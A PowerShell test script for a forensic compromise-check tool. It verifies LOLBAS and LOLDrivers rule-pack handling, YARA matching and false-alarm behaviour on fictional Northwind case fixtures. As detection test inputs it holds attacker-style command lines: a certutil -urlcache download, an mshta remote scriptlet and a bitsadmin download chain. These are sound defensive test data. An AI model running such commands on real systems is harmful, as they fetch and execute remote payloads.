$ErrorActionPreference='Stop'
Set-StrictMode -Version 2.0
function global:ConvertFrom-Json { param([Parameter(ValueFromPipeline=$true)]$InputObject) begin{$b=New-Object Text.StringBuilder} process{[void]$b.AppendLine([string]$InputObject)} end{ Microsoft.PowerShell.Utility\ConvertFrom-Json -InputObject $b.ToString() -NoEnumerate } }
# Runs on a fresh temporary drive folder with the made-up Northwind trace run. Args: app folder, fixtures\northwind folder.
$app=$(if($args.Count -ge 1){$args[0]}else{Join-Path $PSScriptRoot '../pkg60/RAR60'});$fx=$(if($args.Count -ge 2){$args[1]}elseif(Test-Path -LiteralPath (Join-Path $PSScriptRoot '../../fixtures/northwind')){Join-Path $PSScriptRoot '../../fixtures/northwind'}else{Join-Path $PSScriptRoot '../fixtures/northwind'})
if(-not $env:TC_PYTHON -and -not $IsWindows){$env:TC_PYTHON='/usr/bin/python3'}
$env:RAR_DATA=Join-Path ([IO.Path]::GetTempPath()) ('tcrp-'+[guid]::NewGuid());[void](New-Item -ItemType Directory -Path $env:RAR_DATA)
function Get-UiProp {param($O,[string]$N,$D=$null) if($null -ne $O -and $O.PSObject.Properties[$N]){return $O.$N};return $D}
. (Join-Path $app 'V72-Cases.ps1')
. (Join-Path $app 'V72-Mail.ps1');. (Join-Path $app 'V72-Updates.ps1')
$cfgp=Get-TcItConfigPath;$keep=$null;if(Test-Path -LiteralPath $cfgp){$keep=[IO.File]::ReadAllText($cfgp);Remove-Item -LiteralPath $cfgp}
$fail=0; function Check([bool]$ok,[string]$what){ if($ok){"ok   $what"}else{"FAIL $what";$script:fail++} }
try{
$env:RAR_ROOT=$app
$env:RAR_ROOT=$app
# One matter and case per made-up computer; each copy of the Northwind run is changed to tell a different story.
[void](Invoke-UiCaseNewClient ([pscustomobject]@{Name='Northwind Shelters'}))
[void](Invoke-UiItSave ([pscustomobject]@{Name='Northwind MSP';MakeDefault=$true;Tools=@([pscustomobject]@{App='screenconnect';Values=[pscustomobject]@{RelayHost='instance-example-relay.screenconnect.com';Thumbprint='5f2c0a1b9e8d7c6b'}})}))
function ReadJ([string]$p){return ([IO.File]::ReadAllText($p) | ConvertFrom-Json)}
function WriteJ($o,[string]$p){[IO.File]::WriteAllText($p,(ConvertTo-Json -InputObject $o -Depth 12))}
$bad='(?i)AnyDesk|TeamViewer|9b17aa00|AppData|svchost\.exe -k netsvcs-x|SysCheck|sethc|PDF Helper|OneDriveUpdate'
function New-CxCase([string]$Matter,[scriptblock]$Change){
    [void](Invoke-UiCaseNewMatter ([pscustomobject]@{ClientId='Northwind-Shelters';Name=$Matter;PeriodStart='2026-11-02';PeriodEnd='2026-11-05';TimeZone='Eastern Standard Time';AuthBy='Owner';AuthHow='Signed engagement letter';Scope='Office computers'}))
    $ms=@(Get-TcMatterDirs | Where-Object {(Get-TcMatter $_.Name).Name -eq $Matter})[0].Name
    [void](Invoke-UiCaseNewCase ([pscustomobject]@{Matter=$ms;Name='WORKSTATION-01';Kind='Computer';Computer='WORKSTATION-01';Custodian='Sam Example';Owner='The client company';ConsentBasis='Custodian consented in writing'}))
    $oc=Get-TcOpenCase;$rd=Join-Path $oc.CaseObj.Path 'runs\20261125-1349_WORKSTATION-01'
    Copy-Item -LiteralPath (Join-Path $fx 'trace-run') -Destination $rd -Recurse
    $hv=Join-Path $rd 'forensic-v5\raw-ntfs\Amcache.hve'
    if($null -ne $Change){Remove-Item -LiteralPath $hv -Force -ErrorAction SilentlyContinue;& $Change $rd}
    elseif(-not (Test-Path -LiteralPath $hv)){& $(if($env:TC_PYTHON){$env:TC_PYTHON}else{'python'}) (Join-Path $fx 'make_amcache.py') $hv}
    $x=(Get-UiCompromise ([pscustomobject]@{Matter=$ms;Case=$oc.Case})).Json | ConvertFrom-Json
    $r=[pscustomobject]@{Ms=$ms;Case=$oc.Case;C=$oc.CaseObj;X=$x;Q=@{};E=@{}}
    foreach($p in @($x.Parts)){$r.Q[[string]$p.Id]=$p};foreach($e in @($x.Evidence)){$r.E[[string]$e.Id]=$e}
    [void](Invoke-UiCaseClose);return $r
}
$clean={param($rd)
    $i=ReadJ (Join-Path $rd 'inventory.json');$i.Items=@(@($i.Items) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match $bad)});WriteJ $i (Join-Path $rd 'inventory.json')
    WriteJ @(@(ReadJ (Join-Path $rd 'screenconnect-sessions.json')) | Where-Object {[string]$_.Provider -notmatch '9b17aa00'}) (Join-Path $rd 'screenconnect-sessions.json')
    Remove-Item -LiteralPath (Join-Path $rd 'vendor-logs') -Recurse -Force;WriteJ @() (Join-Path $rd 'vendor-log-coverage.json')
    Remove-Item -LiteralPath (Join-Path $rd 'addons-v3.5') -Recurse -Force
    $pf=Join-Path $rd 'rsa-authenticator-v4.5\prefetch-all-program-runs.csv';@(Import-Csv -LiteralPath $pf | Where-Object {$_.Executable -eq 'NOTEPAD.EXE'}) | Export-Csv -LiteralPath $pf -NoTypeInformation -Encoding UTF8
    $ev=Join-Path $rd 'events.csv';@(Import-Csv -LiteralPath $ev | Where-Object {-not ($_.EventId -eq '4624' -and $_.LogonType -eq '10')}) | Export-Csv -LiteralPath $ev -NoTypeInformation -Encoding UTF8
    $p=ReadJ (Join-Path $rd 'persistence.json');$p.Items=@(@($p.Items) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match $bad)});WriteJ $p (Join-Path $rd 'persistence.json')
    foreach($f in 'processes','network','services-running'){$lf=Join-Path $rd ('live-response\'+$f+'.json');WriteJ @(@(ReadJ $lf) | Where-Object {-not ((ConvertTo-Json -InputObject $_ -Compress) -match '(?i)AnyDesk|9b17aa00|AppData|5120|2204|6010')}) $lf}
    $l=ReadJ (Join-Path $rd 'logging-readiness.json');foreach($x in @($l.Logs)){if([string]$x.Key -eq 'Security'){$x.OldestUtc='2026-09-01 00:00:00'}};WriteJ $l (Join-Path $rd 'logging-readiness.json')
    $c=@(ReadJ (Join-Path $rd 'coverage.json'));foreach($x in $c){if([string]$x.Log -eq 'Security'){$x.OldestRetainedUtc='2026-09-01T00:00:00.0000000Z'}};WriteJ $c (Join-Path $rd 'coverage.json')
    Remove-Item -LiteralPath (Join-Path $rd 'forensic-v5\mft') -Recurse -Force
}
function Ids($r,[string]$q){return @(@($r.Q[$q].Ev) | ForEach-Object {$r.E[[string]$_]})}
function Techs($r,[string]$q){return @(@($r.Q[$q].Tech) | ForEach-Object {[string]$_[0]})}

# packs: made from feed files in each maker's format (the app downloads them from the maker)
$rp=Join-Path $fx 'rulepacks'
$root=Join-Path $env:RAR_DATA 'root';[void](New-Item -ItemType Directory -Force -Path $root);$env:RAR_ROOT=$root
$i0=@(Get-TcRulePackInfo);Check (@($i0 | Where-Object {$_.Present}).Count -eq 0) 'no rule packs on a new drive'
$u1=Invoke-UiRulePackUpdate ([pscustomobject]@{Name='loldrivers';From=(Join-Path $rp 'loldrivers-sample.json');Min='1'})
$u2=Invoke-UiRulePackUpdate ([pscustomobject]@{Name='lolbas';From=(Join-Path $rp 'lolbas-sample.json');Min='1'})
$info=@{};foreach($x in @(Get-TcRulePackInfo)){$info[$x.Id]=$x}
Check ($u1.Ok -and $info.loldrivers.Present -and $info.loldrivers.Entries -eq 3 -and $info.loldrivers.SourceSha256 -eq (Get-FileHash -LiteralPath (Join-Path $rp 'loldrivers-sample.json') -Algorithm SHA256).Hash.ToLowerInvariant() -and $info.loldrivers.Licence -eq 'Apache-2.0') 'LOLDrivers pack kept with its source, SHA-256 of the feed and licence; an entry without samples skipped'
Check ($u2.Ok -and $info.lolbas.Present -and $info.lolbas.Entries -eq 3 -and $info.lolbas.Licence -eq 'GPL-3.0') 'LOLBAS pack kept; a command with no tell-tale switch is left out'
$err='';try{[void](Invoke-UiRulePackUpdate ([pscustomobject]@{Name='lolbas';From=(Join-Path $fx 'imports\chainsaw\sigma.csv')}))}catch{$err=$_.Exception.Message}
Check ($err -like '*not JSON*' -and (Get-TcRulePackInfo | Where-Object {$_.Id -eq 'lolbas'}).Entries -eq 3) 'a download that is not the feed is refused and the pack on the drive is kept'
$err='';try{[void](Invoke-UiRulePackUpdate ([pscustomobject]@{Name='loldrivers';From=(Join-Path $rp 'loldrivers-sample.json')}))}catch{$err=$_.Exception.Message}
Check ($err -like 'Only 3 usable entries*expected at least 100*') 'a feed far smaller than the real one is refused'
# LOLBAS: the program and its tell-tale switches, never the program alone
$lb=Read-TcRulePack 'lolbas'
$m1=@(Find-TcLolbasUse 'C:\Windows\System32\certutil.exe -urlcache -f https://cdn.example.net/a.exe C:\Users\Public\a.exe' $lb)
Check ($m1.Count -eq 1 -and $m1[0].Program -eq 'certutil.exe' -and $m1[0].Category -eq 'Download' -and $m1[0].Mitre -eq 'T1105') 'certutil -urlcache -f http... matches LOLBAS "Download" (T1105)'
Check (@(Find-TcLolbasUse 'certutil -hashfile C:\x.exe SHA256' $lb).Count -eq 0 -and @(Find-TcLolbasUse 'C:\Windows\System32\certutil.exe' $lb).Count -eq 0) 'plain certutil, or certutil -hashfile, is not a match'
Check (@(Find-TcLolbasUse 'mshta.exe javascript:a=GetObject("script:https://x.example/p.sct").Exec();close();' $lb).Count -eq 1 -and @(Find-TcLolbasUse 'bitsadmin /create j & bitsadmin /addfile j https://x.example/a.exe C:\a.exe & bitsadmin /resume j' $lb).Count -eq 1) 'mshta with a remote script and a bitsadmin download match'
Check (@(Find-TcLolbasUse 'rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL' $lb).Count -eq 0 -and @(Find-TcLolbasUse 'C:\tools\certutilx.exe -urlcache -f https://a/b' $lb).Count -eq 0) 'ordinary rundll32 and a look-alike name do not match'
# YARA on unsigned programs: the selection, the output, and what happens without YARA
$tr=Join-Path $env:RAR_DATA 'yrun';Copy-Item -LiteralPath (Join-Path $fx 'trace-run') -Destination $tr -Recurse
$sel=@(Get-TcYaraSelection $tr);$sp=@($sel | ForEach-Object {$_.Path})
Check ($sp -contains 'C:\Users\user1\AppData\Roaming\Microsoft\updater\svchost.exe' -and $sp -contains 'C:\Windows\Temp\hidrv.sys' -and $sp -notcontains 'C:\Windows\System32\svchost.exe' -and @($sp | Where-Object {$_ -like '*AnyDesk*'}).Count -eq 0 -and $sel.Count -eq @($sp | Select-Object -Unique).Count) ('YARA selection: only unsigned programs, each once ('+$sel.Count+')')
$yo=@(ConvertFrom-TcYaraOutput @('Stealer_Generic [author="Florian Roth",date="2024"] C:\Users\user1\AppData\Roaming\Microsoft\updater\svchost.exe','error scanning x: could not open','triage_rmm_portable C:\Users\user1\Downloads\a.exe'))
Check ($yo.Count -eq 2 -and $yo[0].Rule -eq 'Stealer_Generic' -and $yo[0].Author -eq 'Florian Roth' -and $yo[1].Author -eq 'traceCORE triage rules') 'YARA output read with the rule author kept'
$ys=Save-TcYaraUnsigned $tr (Join-Path $env:RAR_DATA 'no-toolkit')
$yj=[IO.File]::ReadAllText((Join-Path $tr 'yara-unsigned.json')) | ConvertFrom-Json
Check (-not $ys.Ran -and -not [bool]$yj.Ran -and [string]$yj.Why) ('without the files or YARA it records why and changes nothing: '+[string]$yj.Why)

# the compromise check with the packs: Northwind (attack) and a clean computer
$nwChange={param($rd)
    $hv=Join-Path $rd 'forensic-v5\raw-ntfs\Amcache.hve';& $(if($env:TC_PYTHON){$env:TC_PYTHON}else{'python'}) (Join-Path $fx 'make_amcache.py') $hv
    $pf=Join-Path $rd 'live-response\processes.json';$pr=@(ReadJ $pf);$pr+=[pscustomobject]@{Pid=7001;ParentPid=5120;Name='certutil.exe';Path='C:\Windows\System32\certutil.exe';CommandLine='certutil.exe -urlcache -f https://cdn.example.net/tool.exe C:\Users\Public\tool.exe';Owner='WORKSTATION-01\user1';SessionId=1;StartUtc='2026-11-25 18:40:00';Sha256='a'*64;Signer='Microsoft Windows';SignStatus='Valid'};WriteJ $pr $pf
    WriteJ ([pscustomobject]@{Ran=$true;Why='';Files=@();Rules='test';Matches=@([pscustomobject]@{Rule='Stealer_Generic';Author='Florian Roth';Path='C:\Users\user1\AppData\Roaming\Microsoft\updater\svchost.exe';Sha256='3c9a';Source='Running at collection'})}) (Join-Path $rd 'yara-unsigned.json')}
$nw=New-CxCase 'Wire fraud' $nwChange
$q3=@(Ids $nw 'q3');$q2=@(Ids $nw 'q2')
Check (@($q3 | Where-Object {$_.What -eq 'Known malicious driver loaded: hidrv.sys' -and $_.Detail -like '*SHA-256 matches LOLDrivers*'}).Count -eq 1 -and $nw.Q.q3.V -eq 'confirmed' -and (Techs $nw 'q3') -contains 'T1068') 'a known malicious driver (by hash) is evidence that they are still here (T1068)'
Check (@($q3 | Where-Object {$_.What -like 'YARA rule Stealer_Generic matched svchost.exe' -and $_.Why -like '*running or set to start*'}).Count -eq 1) 'YARA match on a running unsigned program counts'
Check (@($q2 | Where-Object {$_.What -eq 'Windows program misused: certutil.exe (Download)' -and $_.Src -eq 'Live response'}).Count -eq 1 -and $nw.Q.q2.V -eq 'likely' -and (Techs $nw 'q2') -contains 'T1105') 'certutil downloading at collection is evidence for how (T1105); the answer keeps its own confidence'
Check ([string]$nw.X.Basis -like '*rule packs: LOLDrivers (20*), LOLBAS (20*)*') 'the answer says which rule packs it used'
$cv=(Get-UiCoverage ([pscustomobject]@{Matter=$nw.Ms;Case=$nw.Case})).Json | ConvertFrom-Json;$cs=@{};foreach($s in @($cv.Sources)){$cs[[string]$s.Id]=$s}
Check ($cs['Pack-loldrivers'].Status -eq 'ok' -and $cs['Pack-lolbas'].Text -like '3 entries*' -and $cs['YaraUnsigned'].Text -like '0 checked, 1 match*') 'Coverage lists both packs and YARA on unsigned programs'
$cl=New-CxCase 'Clean check' {param($rd) & $clean $rd
    $pf=Join-Path $rd 'live-response\processes.json';$pr=@(ReadJ $pf);$pr+=[pscustomobject]@{Pid=7002;ParentPid=600;Name='certutil.exe';Path='C:\Windows\System32\certutil.exe';CommandLine='certutil -hashfile C:\Users\Public\setup.exe SHA256';Owner='WORKSTATION-01\user1';SessionId=1;StartUtc='2026-11-25 18:40:00';Sha256='a'*64;Signer='Microsoft Windows';SignStatus='Valid'};WriteJ $pr $pf
    $dv=Join-Path $rd 'live-response\drivers.json';WriteJ @() $dv}
Check ($cl.X.Overall -eq 'clear' -and @($cl.X.Evidence).Count -eq 0) ('clean computer with both packs: still no false alarm ('+$cl.X.Overall+')')
$u=Get-UiUpdStatus;Check (@($u.Packs).Count -eq 2 -and @($u.Packs | Where-Object {$_.Present}).Count -eq 2) 'Updates lists both rule packs'
# without packs the check says so
Remove-Item -LiteralPath (Join-Path (Get-TcRulePackDir) 'lolbas.json') -Force
$x=(Get-UiCompromise ([pscustomobject]@{Matter=$cl.Ms;Case=$cl.Case})).Json | ConvertFrom-Json;$cv=(Get-UiCoverage ([pscustomobject]@{Matter=$cl.Ms;Case=$cl.Case})).Json | ConvertFrom-Json
Check ([string]$x.Basis -like '*LOLBAS not on this drive*' -and @($cv.Sources | Where-Object {$_.Id -eq 'Pack-lolbas' -and $_.Status -eq 'none' -and $_.Text -like 'Not on this drive*'}).Count -eq 1) 'a missing pack is stated, not hidden'
}finally{
  [void](Invoke-UiCaseClose)
  if($null -ne $keep){[IO.File]::WriteAllText($cfgp,$keep)}else{Remove-Item -LiteralPath $cfgp -Force -ErrorAction SilentlyContinue}
  if($env:TC_KEEP){"kept: $env:RAR_DATA"}else{Remove-Item -LiteralPath $env:RAR_DATA -Recurse -Force -ErrorAction SilentlyContinue}
}
"$fail failure(s)";if($fail){exit 1}
